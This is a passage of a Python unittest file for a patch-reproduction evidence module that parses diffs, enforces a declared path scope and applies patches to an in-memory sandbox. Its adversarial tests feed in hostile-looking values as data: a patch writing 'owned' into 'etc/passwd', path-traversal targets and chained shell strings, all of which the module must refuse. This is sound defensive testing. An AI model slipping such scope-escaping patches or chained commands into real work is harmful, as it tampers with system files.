"""Targeted unittest evidence for the F13 isolated-patch repro module.

Covers every layer of ``v27_f13_isolated_patch_repro_evidence`` with nominal,
boundary and adversarial cases and ZERO skipped tests.  Pure in-memory
stdlib code: no subprocess, no filesystem, no network, no wall clock.

Run from the repository root (the exact verify command):

    python3 -m unittest discover -s candidate_next/m04 \
        -p test_v27_f13_isolated_patch_repro_evidence.py
"""

from __future__ import annotations

import json
import pathlib
import sys
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))

import v27_f13_isolated_patch_repro_evidence as repro  # noqa: E402

BASE_SHA = "13a1e9220e378a8603512f3467d020c48969b8b0"
SHA64 = "a" * 64
SCOPE = ("candidate_next/m04/pkg/mod.py",)

MODIFY_PATCH = (
    "--- a/candidate_next/m04/pkg/mod.py\n"
    "+++ b/candidate_next/m04/pkg/mod.py\n"
    "@@ -1,3 +1,3 @@\n"
    " line one\n"
    "-line two\n"
    "+line two fixed\n"
    " line three\n"
)

CREATE_PATCH = (
    "--- /dev/null\n"
    "+++ b/candidate_next/m04/pkg/new.py\n"
    "@@ -0,0 +1,2 @@\n"
    "+x = 1\n"
    "+y = 2\n"
)

DELETE_PATCH = (
    "--- a/candidate_next/m04/pkg/gone.py\n"
    "+++ /dev/null\n"
    "@@ -1,1 +0,0 @@\n"
    "-gone\n"
)

PATCHED_TARGET = "candidate_next/m04/pkg/new.py"
DELETED_TARGET = "candidate_next/m04/pkg/gone.py"


def base_sandbox() -> dict:
    """Fresh in-memory sandbox copy of the base tree."""

    return {
        "candidate_next/m04/pkg/mod.py": ["line one", "line two", "line three"],
        "candidate_next/m04/pkg/gone.py": ["gone"],
        "candidate_next/m04/untouched.md": ["keep me"],
    }


def good_command(exit_code: int = 0, output: str = "Ran 7 tests\n\nOK\n") -> dict:
    return {
        "argv": [
            "python3", "-m", "unittest", "discover",
            "-s", "candidate_next/m04",
            "-p", "test_v27_f13_isolated_patch_repro_evidence.py",
        ],
        "exit_code": exit_code,
        "output": output,
    }


def codes(evidence) -> list:
    return [violation.code for violation in evidence.violations]


class TestModuleContract(unittest.TestCase):
    """Mission identity, statuses and exported surface."""

    def test_criterion_identity(self):
        self.assertEqual(repro.CRITERION_ID, "V27-AI-M04-F13-ISOLATED-PATCH-REPRO-E-ba68b462")
        self.assertEqual(repro.DEFECT_REF, "PRODUCT:F13")
        self.assertEqual(repro.ROLE, "M04")
        self.assertEqual(repro.NOT_EXECUTED, "NOT_EXECUTED")
        self.assertTrue(repro.REPRO_SCHEMA.startswith("jarvis.f13."))

    def test_statuses_distinct(self):
        self.assertEqual({repro.RECORDED, repro.REFUSED, repro.BLOCKED},
                         {"RECORDED", "REFUSED", "BLOCKED"})

    def test_all_exports_exist(self):
        for name in repro.__all__:
            self.assertTrue(hasattr(repro, name), name)


class TestValidateBaseSha(unittest.TestCase):
    def test_valid_40_hex(self):
        value, violations = repro.validate_base_sha(BASE_SHA)
        self.assertEqual(value, BASE_SHA)
        self.assertEqual(violations, ())

    def test_valid_64_hex(self):
        value, violations = repro.validate_base_sha(SHA64)
        self.assertEqual(value, SHA64)
        self.assertEqual(violations, ())

    def test_invalid_values_refused(self):
        bad = [
            None, 123, True, b"a" * 40, ["13a1e"],
            BASE_SHA.upper(),          # uppercase refused
            BASE_SHA + "0",            # 41 chars refused
            BASE_SHA[:39],             # 39 chars refused
            "z" * 40,                  # non-hex refused
            " " + BASE_SHA,            # whitespace refused
            BASE_SHA[:20] + "_" + BASE_SHA[21:],  # separator refused
        ]
        for raw in bad:
            with self.subTest(raw=raw):
                value, violations = repro.validate_base_sha(raw)
                self.assertIsNone(value)
                self.assertEqual([v.code for v in violations], ["INVALID_BASE_SHA"])
                self.assertEqual(violations[0].path, "base_sha")


class TestCanonicalScopePath(unittest.TestCase):
    def test_canonical_paths_accepted(self):
        for raw in ("a/b.py", "file.txt", "a b/c.py", "a/" + "b" * 254):
            with self.subTest(raw=raw):
                self.assertEqual(repro.canonical_scope_path(raw), raw)

    def test_boundary_max_length(self):
        self.assertEqual(repro.canonical_scope_path("x" * repro.MAX_PATH_LEN),
                         "x" * repro.MAX_PATH_LEN)
        self.assertIsNone(repro.canonical_scope_path("x" * (repro.MAX_PATH_LEN + 1)))

    def test_non_canonical_never_repaired(self):
        bad = [
            None, 123, b"a/b.py", "", " x", "x ", "a\\b", "a\x00b",
            "/abs/path", "C:/x", "a//b", "./a", "a/./b", "a/../b", "..",
            "a /b", "a/ b",  # component whitespace is not repaired
        ]
        for raw in bad:
            with self.subTest(raw=raw):
                self.assertIsNone(repro.canonical_scope_path(raw))


class TestValidateScope(unittest.TestCase):
    def test_valid_scope_canonical_tuple(self):
        value, violations = repro.validate_scope(["a/b.py", "c/d.py"])
        self.assertEqual(value, ("a/b.py", "c/d.py"))
        self.assertEqual(violations, ())

    def test_string_scope_refused_not_iterated(self):
        for raw in ("a/b.py", b"a/b.py"):
            with self.subTest(raw=raw):
                value, violations = repro.validate_scope(raw)
                self.assertIsNone(value)
                self.assertEqual(violations[0].code, "INVALID_SCOPE_PATH")

    def test_non_sequence_refused(self):
        for raw in (None, 7, {"a/b.py"}, {"a/b.py": 1}):
            with self.subTest(raw=raw):
                value, violations = repro.validate_scope(raw)
                self.assertIsNone(value)
                self.assertEqual(violations[0].code, "INVALID_SCOPE_PATH")

    def test_empty_scope_refused(self):
        value, violations = repro.validate_scope([])
        self.assertIsNone(value)
        self.assertEqual(violations[0].code, "EMPTY_SCOPE")

    def test_scope_size_boundary(self):
        ok = [f"f{i}.py" for i in range(repro.MAX_SCOPE_PATHS)]
        value, violations = repro.validate_scope(ok)
        self.assertEqual(len(value), repro.MAX_SCOPE_PATHS)
        self.assertEqual(violations, ())
        value, violations = repro.validate_scope(ok + ["extra.py"])
        self.assertIsNone(value)
        self.assertEqual(violations[0].code, "INVALID_SCOPE_PATH")

    def test_duplicate_and_invalid_entries(self):
        value, violations = repro.validate_scope(["a.py", "a.py", "/abs"])
        self.assertIsNone(value)
        self.assertEqual([v.code for v in violations],
                         ["DUPLICATE_SCOPE_PATH", "INVALID_SCOPE_PATH"])
        self.assertEqual(violations[0].path, "a.py")
        self.assertEqual(violations[1].path, "scope[2]")


class TestParsePatchNominal(unittest.TestCase):
    def test_modify_with_git_metadata_lines(self):
        raw = (
            "diff --git a/pkg/mod.py b/pkg/mod.py\n"
            "index 83db48f..0b1d0a5 100644\n"
            "--- a/pkg/mod.py\n"
            "+++ b/pkg/mod.py\n"
            "@@ -1,3 +1,4 @@\n"
            " line one\n"
            "-line two\n"
            "+line two fixed\n"
            "+inserted\n"
            " line three\n"
        )
        files, violations = repro.parse_patch(raw)
        self.assertEqual(violations, ())
        self.assertEqual(len(files), 1)
        self.assertEqual(files[0].path, "pkg/mod.py")
        self.assertEqual(files[0].kind, "modify")
        self.assertEqual(len(files[0].hunks), 1)

    def test_omitted_counts_default_to_one(self):
        raw = "--- a/f.py\n+++ b/f.py\n@@ -1 +1 @@\n-a\n+b\n"
        files, violations = repro.parse_patch(raw)
        self.assertEqual(violations, ())
        hunk = files[0].hunks[0]
        self.assertEqual((hunk.old_start, hunk.old_count, hunk.new_start, hunk.new_count),
                         (1, 1, 1, 1))

    def test_section_text_after_header(self):
        raw = "--- a/f.py\n+++ b/f.py\n@@ -1,2 +1,2 @@ class C:\n-a\n+b\n x\n"
        files, violations = repro.parse_patch(raw)
        self.assertEqual(violations, ())
        self.assertEqual(files[0].hunks[0].old_start, 1)

    def test_create_and_delete_kinds(self):
        files, violations = repro.parse_patch(CREATE_PATCH)
        self.assertEqual(violations, ())
        self.assertEqual(files[0].kind, "create")
        self.assertEqual(files[0].hunks[0].old_count, 0)

        files, violations = repro.parse_patch(DELETE_PATCH)
        self.assertEqual(violations, ())
        self.assertEqual(files[0].kind, "delete")
        self.assertEqual(files[0].hunks[0].new_count, 0)

    def test_multiple_files_and_hunks(self):
        raw = MODIFY_PATCH + CREATE_PATCH
        files, violations = repro.parse_patch(raw)
        self.assertEqual(violations, ())
        self.assertEqual([f.kind for f in files], ["modify", "create"])

    def test_utf8_bytes_same_as_str(self):
        files_bytes, v1 = repro.parse_patch(MODIFY_PATCH.encode("utf-8"))
        files_str, v2 = repro.parse_patch(MODIFY_PATCH)
        self.assertEqual(v1, ())
        self.assertEqual(v2, ())
        self.assertEqual(files_bytes, files_str)

    def test_missing_trailing_newline_accepted(self):
        files, violations = repro.parse_patch(MODIFY_PATCH.rstrip("\n"))
        self.assertEqual(violations, ())
        self.assertEqual(len(files), 1)


class TestParsePatchAdversarial(unittest.TestCase):
    def assert_malformed(self, raw, needle=None):
        files, violations = repro.parse_patch(raw)
        self.assertIsNone(files, repr(raw)[:60])
        self.assertEqual(violations[0].code, "MALFORMED_PATCH")
        if needle is not None:
            self.assertIn(needle, violations[0].message)

    def test_non_utf8_bytes(self):
        files, violations = repro.parse_patch(b"--- a/\xff\xfe\n\xff")
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "MALFORMED_PATCH")
        self.assertIn("UTF-8", violations[0].message)

    def test_wrong_types(self):
        for raw in (None, 7, ["--- a/f"], {"patch": "x"}):
            with self.subTest(raw=raw):
                self.assert_malformed(raw, "str or bytes")

    def test_patch_size_limit(self):
        raw = "x" * (repro.MAX_PATCH_BYTES + 1)
        files, violations = repro.parse_patch(raw)
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "PATCH_TOO_LARGE")

    def test_empty_patches(self):
        for raw in ("", "   \n\n  \n"):
            with self.subTest(raw=repr(raw)):
                self.assert_malformed(raw, "empty")

    def test_no_file_section(self):
        self.assert_malformed("diff --git a/x b/x\n", "no file section")

    def test_unsupported_line_binary(self):
        self.assert_malformed(
            "Binary files a/f and b/f differ\n", "Unsupported or malformed")

    def test_missing_plus_line(self):
        self.assert_malformed("--- a/f\n@@ -1,1 +1,1 @@\n-a\n+b\n",
                              "no matching '+++'")

    def test_timestamped_header_tab_refused(self):
        self.assert_malformed(
            "--- a/f\t2026-01-01\n+++ b/f\t2026-01-02\n@@ -1,1 +1,1 @@\n-a\n+b\n",
            "Timestamped")

    def test_missing_a_b_prefix(self):
        self.assert_malformed("--- f\n+++ b/f\n@@ -1,1 +1,1 @@\n-a\n+b\n",
                              "must use a/, b/ or /dev/null")

    def test_empty_prefixed_name(self):
        self.assert_malformed("--- a/\n+++ b/f\n@@ -1,1 +1,1 @@\n-a\n+b\n")

    def test_dev_null_both_sides(self):
        self.assert_malformed("--- /dev/null\n+++ /dev/null\n", "both sides")

    def test_rename_refused_with_offending_new_path(self):
        files, violations = repro.parse_patch(
            "--- a/old.py\n+++ b/new.py\n@@ -1,1 +1,1 @@\n-a\n+b\n")
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "MALFORMED_PATCH")
        self.assertIn("Rename", violations[0].message)
        self.assertEqual(violations[0].path, "new.py")

    def test_file_without_hunks(self):
        self.assert_malformed("--- a/f\n+++ b/f\n", "no hunks")

    def test_malformed_hunk_headers(self):
        bad_headers = (
            "@@ not a header @@",
            "@@ -1,1 +1,1 @@ a@b",  # '@' inside section text
            "@@+1,1 -1,1 @@",
        )
        for header in bad_headers:
            with self.subTest(header=header):
                self.assert_malformed(
                    f"--- a/f\n+++ b/f\n{header}\n-a\n+b\n", "Malformed hunk header")

    def test_noop_hunk_refused(self):
        self.assert_malformed("--- a/f\n+++ b/f\n@@ -0,0 +0,0 @@\n",
                              "changes nothing")

    def test_no_newline_marker_refused(self):
        # A '\' marker encountered while the hunk counts are still owed.
        self.assert_malformed(
            "--- a/f\n+++ b/f\n@@ -1,2 +1,2 @@\n-a\n"
            "\\ No newline at end of file\n",
            "no-newline")

    def test_empty_body_line_refused(self):
        self.assert_malformed("--- a/f\n+++ b/f\n@@ -1,1 +1,1 @@\n-a\n\n",
                              "truncated line")

    def test_hunk_count_short_changed(self):
        self.assert_malformed(
            "--- a/f\n+++ b/f\n@@ -1,2 +1,1 @@\n-a\nX junk\n", "counts")

    def test_body_line_too_long(self):
        long_line = "-" + "x" * (repro.MAX_LINE_LEN + 1)
        files, violations = repro.parse_patch(
            f"--- a/f\n+++ b/f\n@@ -1,1 +1,1 @@\n{long_line}\n+ok\n")
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "MALFORMED_PATCH")
        self.assertIn("exceeds", violations[0].message)

    def test_hunk_limit(self):
        hunks = "@@ -0,0 +1,1 @@\n+x\n" * (repro.MAX_HUNKS_PER_FILE + 1)
        files, violations = repro.parse_patch("--- /dev/null\n+++ b/f\n" + hunks)
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "HUNK_LIMIT")

    def test_body_line_limit(self):
        body = "+x\n" * (repro.MAX_HUNK_BODY_LINES + 1)
        files, violations = repro.parse_patch(
            f"--- /dev/null\n+++ b/f\n@@ -0,0 +1,{repro.MAX_HUNK_BODY_LINES + 1} @@\n{body}")
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "MALFORMED_PATCH")
        self.assertIn("hunk body lines", violations[0].message)

    def test_file_limit(self):
        one = "--- /dev/null\n+++ b/f{n}.py\n@@ -0,0 +1,1 @@\n+x\n"
        raw = "".join(one.format(n=i) for i in range(repro.MAX_PATCH_FILES + 1))
        files, violations = repro.parse_patch(raw)
        self.assertIsNone(files)
        self.assertEqual(violations[0].code, "FILE_LIMIT")


class TestScopeEnforcement(unittest.TestCase):
    def test_in_scope_passes(self):
        files, _ = repro.parse_patch(MODIFY_PATCH)
        self.assertEqual(repro.out_of_scope_paths(files, SCOPE), ())

    def test_out_of_scope_reported_in_order_without_dupes(self):
        raw = (
            "--- /dev/null\n+++ b/evil/second.py\n@@ -0,0 +1,1 @@\n+x\n"
            + MODIFY_PATCH
            + "--- /dev/null\n+++ b/evil/second.py\n@@ -0,0 +1,1 @@\n+y\n"
            + "--- /dev/null\n+++ b/evil/first.py\n@@ -0,0 +1,1 @@\n+z\n"
        )
        files, _ = repro.parse_patch(raw)
        offending = repro.out_of_scope_paths(files, SCOPE)
        self.assertEqual(offending, ("evil/second.py", "evil/first.py"))

    def test_exact_match_only_no_prefix_grant(self):
        files, _ = repro.parse_patch(
            "--- /dev/null\n+++ b/candidate_next/m04/pkg/sub/deep.py\n"
            "@@ -0,0 +1,1 @@\n+x\n")
        self.assertEqual(repro.out_of_scope_paths(files, SCOPE),
                         ("candidate_next/m04/pkg/sub/deep.py",))

    def test_traversal_escape_is_out_of_scope(self):
        files, _ = repro.parse_patch(
            "--- /dev/null\n+++ b/../escape.py\n@@ -0,0 +1,1 @@\n+x\n")
        self.assertEqual(repro.out_of_scope_paths(files, SCOPE), ("../escape.py",))


class TestRenderMinimalDiff(unittest.TestCase):
    def test_git_metadata_stripped(self):
        files, _ = repro.parse_patch(
            "diff --git a/f.py b/f.py\nindex abc..def 100644\n" + MODIFY_PATCH)
        rendered = repro.render_minimal_diff(files)
        self.assertNotIn("diff --git", rendered)
        self.assertNotIn("index ", rendered)
        self.assertTrue(rendered.startswith("--- a/candidate_next/m04/pkg/mod.py\n"))
        self.assertTrue(rendered.endswith("\n"))

    def test_create_render_uses_dev_null(self):
        files, _ = repro.parse_patch(CREATE_PATCH)
        rendered = repro.render_minimal_diff(files)
        self.assertIn("--- /dev/null", rendered)
        self.assertIn(f"+++ b/{PATCHED_TARGET}", rendered)

    def test_delete_render_uses_dev_null(self):
        files, _ = repro.parse_patch(DELETE_PATCH)
        rendered = repro.render_minimal_diff(files)
        self.assertIn(f"--- a/{DELETED_TARGET}", rendered)
        self.assertIn("+++ /dev/null", rendered)

    def test_parse_render_parse_is_stable(self):
        files, _ = repro.parse_patch(MODIFY_PATCH + CREATE_PATCH + DELETE_PATCH)
        once = repro.render_minimal_diff(files)
        files2, violations = repro.parse_patch(once)
        self.assertEqual(violations, ())
        self.assertEqual(repro.render_minimal_diff(files2), once)


class TestTextToLines(unittest.TestCase):
    def test_trailing_newline_convention(self):
        self.assertEqual(repro.text_to_lines("a\nb\n"), ("a", "b"))
        self.assertEqual(repro.text_to_lines("a\nb"), ("a", "b"))
        self.assertEqual(repro.text_to_lines("a"), ("a",))
        # A lone newline is one blank line; empty text is zero lines.
        self.assertEqual(repro.text_to_lines("\n"), ("",))
        self.assertEqual(repro.text_to_lines(""), ())

    def test_non_str_raises_type_error(self):
        for raw in (b"a\n", 7, None, ["a"]):
            with self.subTest(raw=raw):
                with self.assertRaises(TypeError):
                    repro.text_to_lines(raw)


class TestApplyPatchNominal(unittest.TestCase):
    def setUp(self):
        self.sandbox = base_sandbox()
        self.snapshot = json.loads(json.dumps(self.sandbox))

    def _files(self, *patches):
        files, violations = repro.parse_patch("".join(patches))
        self.assertEqual(violations, ())
        return files

    def test_modify_content_and_untouched_files(self):
        after, violations = repro.apply_patch(self.sandbox, self._files(MODIFY_PATCH))
        self.assertEqual(violations, ())
        self.assertEqual(
            after["candidate_next/m04/pkg/mod.py"],
            ("line one", "line two fixed", "line three"))
        self.assertEqual(after["candidate_next/m04/untouched.md"], ("keep me",))

    def test_caller_mapping_never_mutated(self):
        repro.apply_patch(self.sandbox, self._files(MODIFY_PATCH))
        self.assertEqual(self.sandbox, self.snapshot)

    def test_create_and_delete(self):
        after, violations = repro.apply_patch(
            self.sandbox, self._files(CREATE_PATCH, DELETE_PATCH))
        self.assertEqual(violations, ())
        self.assertEqual(after[PATCHED_TARGET], ("x = 1", "y = 2"))
        self.assertNotIn(DELETED_TARGET, after)

    def test_insertion_hunk_old_count_zero(self):
        raw = ("--- a/candidate_next/m04/pkg/mod.py\n"
               "+++ b/candidate_next/m04/pkg/mod.py\n"
               "@@ -2,0 +3,1 @@\n+inserted\n")
        after, violations = repro.apply_patch(self.sandbox, self._files(raw))
        self.assertEqual(violations, ())
        self.assertEqual(after["candidate_next/m04/pkg/mod.py"],
                         ("line one", "inserted", "line two", "line three"))

    def test_multiple_ordered_hunks(self):
        raw = (
            "--- a/candidate_next/m04/pkg/mod.py\n"
            "+++ b/candidate_next/m04/pkg/mod.py\n"
            "@@ -1,1 +1,1 @@\n-line one\n+ONE\n"
            "@@ -3,1 +3,1 @@\n-line three\n+THREE\n"
        )
        after, violations = repro.apply_patch(self.sandbox, self._files(raw))
        self.assertEqual(violations, ())
        self.assertEqual(after["candidate_next/m04/pkg/mod.py"],
                         ("ONE", "line two", "THREE"))


class TestApplyPatchAdversarial(unittest.TestCase):
    def setUp(self):
        self.sandbox = base_sandbox()
        self.snapshot = json.loads(json.dumps(self.sandbox))

    def _files(self, raw):
        files, violations = repro.parse_patch(raw)
        self.assertEqual(violations, ())
        return files

    def assert_blocked_on(self, raw, code, path):
        after, violations = repro.apply_patch(self.sandbox, self._files(raw))
        self.assertIsNone(after)
        self.assertEqual(violations[0].code, code)
        self.assertEqual(violations[0].path, path)
        self.assertEqual(self.sandbox, self.snapshot, "caller mapping mutated")

    def test_modify_missing_file(self):
        raw = ("--- a/pkg/ghost.py\n+++ b/pkg/ghost.py\n"
               "@@ -1,1 +1,1 @@\n-a\n+b\n")
        self.assert_blocked_on(raw, "SANDBOX_MISSING_FILE", "pkg/ghost.py")

    def test_delete_missing_file(self):
        raw = "--- a/pkg/ghost.py\n+++ /dev/null\n@@ -1,1 +0,0 @@\n-x\n"
        self.assert_blocked_on(raw, "SANDBOX_MISSING_FILE", "pkg/ghost.py")

    def test_create_existing_target(self):
        raw = ("--- /dev/null\n+++ b/candidate_next/m04/pkg/gone.py\n"
               "@@ -0,0 +1,1 @@\n+x\n")
        self.assert_blocked_on(raw, "TARGET_EXISTS", "candidate_next/m04/pkg/gone.py")

    def test_create_with_context_lines_refused(self):
        # Hand-crafted section: parsing already refuses miscounted create
        # hunks, so this apply_patch guard is exercised directly.
        hunk = repro.Hunk(0, 0, 1, 1, (" not added",))
        section = repro.FilePatch("pkg/new.py", "create", (hunk,))
        after, violations = repro.apply_patch(self.sandbox, (section,))
        self.assertIsNone(after)
        self.assertEqual(violations[0].code, "CONTEXT_MISMATCH")
        self.assertIn("added lines", violations[0].message)

    def test_context_mismatch_wrong_content(self):
        raw = ("--- a/candidate_next/m04/pkg/mod.py\n"
               "+++ b/candidate_next/m04/pkg/mod.py\n"
               "@@ -1,1 +1,1 @@\n-nope\n+b\n")
        self.assert_blocked_on(raw, "CONTEXT_MISMATCH",
                               "candidate_next/m04/pkg/mod.py")

    def test_context_mismatch_out_of_order_hunks(self):
        raw = (
            "--- a/candidate_next/m04/pkg/mod.py\n"
            "+++ b/candidate_next/m04/pkg/mod.py\n"
            "@@ -3,1 +3,1 @@\n-line three\n+THREE\n"
            "@@ -1,1 +1,1 @@\n-line one\n+ONE\n"
        )
        self.assert_blocked_on(raw, "CONTEXT_MISMATCH",
                               "candidate_next/m04/pkg/mod.py")

    def test_out_of_range_hunk(self):
        # Counts are parse-legal, but the hunk claims more old lines than
        # the sandbox file holds.
        raw = ("--- a/candidate_next/m04/pkg/mod.py\n"
               "+++ b/candidate_next/m04/pkg/mod.py\n"
               "@@ -2,3 +1,0 @@\n-line two\n-x\n-line three\n")
        self.assert_blocked_on(raw, "CONTEXT_MISMATCH",
                               "candidate_next/m04/pkg/mod.py")

    def test_hand_crafted_lying_new_count(self):
        # Context matches the sandbox, but the advertised new_count lies.
        hunk = repro.Hunk(1, 1, 1, 5, (" line one", "+whatever"))
        section = repro.FilePatch("candidate_next/m04/pkg/mod.py", "modify",
                                  (hunk,))
        after, violations = repro.apply_patch(self.sandbox, (section,))
        self.assertIsNone(after)
        self.assertEqual(violations[0].code, "CONTEXT_MISMATCH")
        self.assertIn("new count", violations[0].message)

    def test_atomicity_second_file_failure_leaves_first_unapplied(self):
        files, violations = repro.parse_patch(
            MODIFY_PATCH
            + "--- a/pkg/ghost.py\n+++ /dev/null\n@@ -1,1 +0,0 @@\n-x\n")
        self.assertEqual(violations, ())
        after, violations = repro.apply_patch(self.sandbox, files)
        self.assertIsNone(after)
        self.assertEqual(self.sandbox, self.snapshot)

    def test_invalid_sandbox_shapes(self):
        bad_sandboxes = [
            ["not", "a", "mapping"],
            "string sandbox",
            {"f.py": "plain string not lines"},
            {"/abs/path.py": ["x"]},
            {"../esc.py": ["x"]},
            {"f.py": ["x", 42]},  # non-str line
            {"f.py": ["x" * (repro.MAX_LINE_LEN + 1)]},
            {"f.py": tuple("L%d" % i for i in range(repro.MAX_FILE_LINES + 1))},
            {f"f{i}.py": ["x"] for i in range(repro.MAX_SANDBOX_FILES + 1)},
        ]
        files, _ = repro.parse_patch(CREATE_PATCH)
        for sandbox in bad_sandboxes:
            with self.subTest(sandbox=type(sandbox).__name__):
                after, violations = repro.apply_patch(sandbox, files)
                self.assertIsNone(after)
                self.assertEqual(violations[0].code, "INVALID_SANDBOX")


class TestRecordTestEvidence(unittest.TestCase):
    def test_nominal_pass(self):
        test, violations = repro.record_test_evidence(
            ["python3", "-m", "unittest", "discover"], 0, "Ran 3 tests\n\nOK\n")
        self.assertEqual(violations, ())
        self.assertEqual(test.argv, ("python3", "-m", "unittest", "discover"))
        self.assertTrue(test.passed)
        self.assertFalse(test.truncated)
        self.assertEqual(test.total_output_lines, 3)
        self.assertEqual(test.output_tail, ("Ran 3 tests", "", "OK"))
        self.assertIn("exit code 0", test.citation)
        self.assertEqual(test.as_dict()["exit_code"], 0)

    def test_empty_output(self):
        test, violations = repro.record_test_evidence(["python3", "t"], 0, "")
        self.assertEqual(violations, ())
        self.assertEqual(test.total_output_lines, 0)
        self.assertEqual(test.output_tail, ())

    def test_shell_string_refused(self):
        test, violations = repro.record_test_evidence(
            "pytest -q && echo done", 0, "OK\n")
        self.assertIsNone(test)
        self.assertEqual(violations[0].code, "INVALID_COMMAND")
        self.assertIn("Shell command strings are refused", violations[0].message)

    def test_argv_shape_refused(self):
        bad = [
            None, 7, [], ("",), ("python3", ""), ("python3", 7),
            ["python3"] * (repro.MAX_ARGV_ITEMS + 1),
            ["python3", "x" * (repro.MAX_ARG_LEN + 1)],
        ]
        for argv in bad:
            with self.subTest(argv=str(argv)[:40]):
                test, violations = repro.record_test_evidence(argv, 0, "OK\n")
                self.assertIsNone(test)
                self.assertEqual(violations[0].code, "INVALID_COMMAND")

    def test_non_python3_interpreter_refused(self):
        for argv in (["python", "t.py"], ["/usr/bin/python3.12", "t.py"],
                     ["bash", "-c", "pytest"]):
            with self.subTest(argv=argv[0]):
                test, violations = repro.record_test_evidence(argv, 0, "OK\n")
                self.assertIsNone(test)
                self.assertIn("python3", violations[0].message)

    def test_exit_code_types(self):
        for raw in (True, False, None, "0", 0.0):
            with self.subTest(raw=raw):
                test, violations = repro.record_test_evidence(["python3", "t"], raw, "OK\n")
                self.assertIsNone(test)
                self.assertEqual(violations[0].code, "INVALID_EXIT_CODE")

    def test_failing_exit_code_recorded_not_passed(self):
        test, violations = repro.record_test_evidence(
            ["python3", "t"], 1, "FAILED (failures=1)\n")
        self.assertEqual(violations, ())
        self.assertFalse(test.passed)
        self.assertIn("exit code 1", test.citation)

    def test_output_type_and_size(self):
        test, violations = repro.record_test_evidence(["python3", "t"], 0, b"bytes")
        self.assertIsNone(test)
        self.assertEqual(violations[0].code, "INVALID_OUTPUT")
        test, violations = repro.record_test_evidence(
            ["python3", "t"], 0, "x" * (repro.MAX_OUTPUT_BYTES + 1))
        self.assertIsNone(test)
        self.assertEqual(violations[0].code, "OUTPUT_TOO_LARGE")

    def test_tail_keeps_last_lines_and_flags_truncation(self):
        out = "\n".join(f"line {i}" for i in range(20)) + "\n"
        test, violations = repro.record_test_evidence(["python3", "t"], 0, out)
        self.assertEqual(violations, ())
        self.assertTrue(test.truncated)
        self.assertEqual(test.total_output_lines, 20)
        self.assertEqual(test.output_tail, tuple(f"line {i}" for i in range(8, 20)))
        self.assertIn("leading output omitted", test.citation)

    def test_citation_byte_budget_shrinks_tail(self):
        out = "\n".join("x" * 400 for _ in range(repro.MAX_CITATION_LINES)) + "\n"
        test, violations = repro.record_test_evidence(["python3", "t"], 0, out)
        self.assertEqual(violations, ())
        self.assertLess(len(test.output_tail), repro.MAX_CITATION_LINES)
        self.assertLessEqual(len("\n".join(test.output_tail).encode("utf-8")),
                             repro.MAX_CITATION_BYTES)

    def test_multiple_violations_collected(self):
        test, violations = repro.record_test_evidence("shell", "0", None)
        self.assertIsNone(test)
        self.assertEqual([v.code for v in violations],
                         ["INVALID_COMMAND", "INVALID_EXIT_CODE", "INVALID_OUTPUT"])


class TestBuildReproEvidenceNominal(unittest.TestCase):
    def setUp(self):
        self.sandbox = base_sandbox()
        self.evidence = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, self.sandbox, good_command())

    def test_recorded_with_success(self):
        self.assertEqual(self.evidence.status, repro.RECORDED)
        self.assertTrue(self.evidence.success_claim_allowed)
        self.assertEqual(self.evidence.base_sha, BASE_SHA)
        self.assertEqual(self.evidence.scope, SCOPE)
        self.assertEqual(self.evidence.violations, ())
        self.assertEqual(self.evidence.out_of_scope, ())
        self.assertIsNone(self.evidence.blocker)
        self.assertIsNotNone(self.evidence.minimal_diff)
        self.assertIn("line two fixed", self.evidence.minimal_diff)

    def test_diff_limited_to_declared_paths(self):
        touched = [
            line[6:] for line in self.evidence.minimal_diff.splitlines()
            if line.startswith("+++ b/")
        ]
        self.assertEqual(touched, list(SCOPE))

    def test_sandbox_hashes_differ_and_caller_untouched(self):
        self.assertNotEqual(self.evidence.sandbox_before_hash,
                            self.evidence.sandbox_after_hash)
        self.assertEqual(len(self.evidence.sandbox_before_hash), 64)
        self.assertEqual(self.sandbox["candidate_next/m04/pkg/mod.py"],
                         ["line one", "line two", "line three"])

    def test_failure_recorded_honestly_without_success_claim(self):
        evidence = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, self.sandbox,
            good_command(exit_code=1, output="FAILED (failures=2)\n"))
        self.assertEqual(evidence.status, repro.RECORDED)
        self.assertFalse(evidence.success_claim_allowed)
        self.assertIn("exit code 1", evidence.test.citation)

    def test_deterministic_and_json_serializable(self):
        again = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, base_sandbox(), good_command())
        first = json.dumps(self.evidence.as_dict(), sort_keys=True)
        second = json.dumps(again.as_dict(), sort_keys=True)
        self.assertEqual(first, second)

    def test_tree_hash_independent_of_key_order(self):
        reordered = {k: list(v) for k, v in reversed(list(base_sandbox().items()))}
        evidence = repro.build_repro_evidence(
            BASE_SHA, list(SCOPE), MODIFY_PATCH, reordered, good_command())
        self.assertEqual(evidence.sandbox_before_hash,
                         self.evidence.sandbox_before_hash)


class TestBuildReproEvidenceRefused(unittest.TestCase):
    def setUp(self):
        self.sandbox = base_sandbox()

    def test_invalid_base_sha(self):
        evidence = repro.build_repro_evidence(
            "not-a-sha", list(SCOPE), MODIFY_PATCH, self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertIsNone(evidence.base_sha)
        self.assertIn("INVALID_BASE_SHA", evidence.blocker)
        self.assertIsNone(evidence.minimal_diff)

    def test_invalid_scope(self):
        evidence = repro.build_repro_evidence(
            BASE_SHA, [], MODIFY_PATCH, self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertIn("EMPTY_SCOPE", evidence.blocker)
        self.assertEqual(evidence.as_dict()["declared_scope"], [])

    def test_out_of_scope_patch_refused_with_offending_path(self):
        raw = ("--- /dev/null\n+++ b/etc/passwd\n@@ -0,0 +1,1 @@\n+owned\n"
               + MODIFY_PATCH)
        evidence = repro.build_repro_evidence(BASE_SHA, list(SCOPE), raw,
                                              self.sandbox, good_command())
        self.assertEqual(evidence.status, repro.REFUSED)
        self.assertEqual(evidence.out_of_scope, ("etc/passwd",))
        undeclared = [v for v in evidence.violations
                      if v.code == "UNDECLARED_PATH"]
